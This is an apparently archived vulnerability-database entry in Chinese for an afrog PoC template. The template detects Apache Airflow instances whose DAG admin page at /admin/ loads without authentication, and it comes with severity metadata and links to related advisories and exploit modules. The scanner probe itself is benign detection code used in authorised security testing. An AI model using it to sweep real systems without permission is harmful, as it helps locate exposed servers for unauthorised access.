---
title: 'airflow-unauth: Airflow Unauth'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Airflow
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/airflow-unauth.yaml
biupoc_url: https://poc.biu.life/ti/_0YCCHb4aIJmxB2EdU6h285DiOE5z_M2Galcwop5BdgJJKP5lvqYECjTX8Nnww
references:
- https://www.invicti.com/web-application-vulnerabilities/apache-airflow-unauthorized-access-vulnerability
- https://www.acunetix.com/vulnerabilities/web/apache-airflow-unauthorized-access-vulnerability/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2020/CVE-2020-13927.yaml
- https://vulners.com/nuclei/NUCLEI:CVE-2021-38540
- https://www.exploit-db.com/exploits/49927
- https://ian.sh/airflow
- https://pberba.github.io/security/2021/06/05/cve-2020-11978/
- https://www.rapid7.com/db/modules/exploit/linux/http/apache_airflow_dag_rce/
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/airflow-unauth.yml
- https://www.miggo.io/vulnerability-database/cve/CVE-2023-25695
---

# airflow-unauth: Airflow Unauth

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_0YCCHb4aIJmxB2EdU6h285DiOE5z_M2Galcwop5BdgJJKP5lvqYECjTX8Nnww) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Airflow
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

app="APACHE-Airflow"

## PoC

```yaml
id: airflow-unauth

info:
  name: Airflow Unauth
  author: pa55w0rd
  severity: high
  verified: true
  description: |-
    app="APACHE-Airflow"
  tags: airflow,unauth
  created: 2023/07/07

rules:
  r0:
    request:
      method: GET
      path: /admin/
    expression: response.status == 200 && response.body.bcontains(b"<title>Airflow - DAGs</title>")
expression: r0()
```

独立文件：[`pocs/2025/2025_airflow-unauth-airflow-unauth.yaml`](../../pocs/2025/2025_airflow-unauth-airflow-unauth.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/unauthorized/airflow-unauth.yaml
- https://www.invicti.com/web-application-vulnerabilities/apache-airflow-unauthorized-access-vulnerability
- https://www.acunetix.com/vulnerabilities/web/apache-airflow-unauthorized-access-vulnerability/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2020/CVE-2020-13927.yaml
- https://vulners.com/nuclei/NUCLEI:CVE-2021-38540
- https://www.exploit-db.com/exploits/49927
- https://ian.sh/airflow
- https://pberba.github.io/security/2021/06/05/cve-2020-11978/
- https://www.rapid7.com/db/modules/exploit/linux/http/apache_airflow_dag_rce/
- https://github.com/chaitin/xray-plugins/blob/main/poc/manual/airflow-unauth.yml
- https://www.miggo.io/vulnerability-database/cve/CVE-2023-25695
